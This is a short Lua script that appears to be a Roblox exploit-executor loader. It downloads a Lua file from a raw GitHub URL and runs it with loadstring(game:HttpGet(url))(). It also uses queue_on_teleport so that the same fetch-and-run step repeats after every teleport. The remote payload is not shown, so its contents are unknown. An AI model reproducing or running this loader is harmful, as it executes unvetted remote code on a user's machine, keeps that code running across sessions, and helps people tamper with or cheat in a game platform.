local url = "https://raw.githubusercontent.com/wedfwef3/rtr.github.io/refs/heads/main/ere.lua"
if queue_on_teleport then
    queue_on_teleport(('loadstring(game:HttpGet("%s"))()'):format(url))
end
loadstring(game:HttpGet(url))()
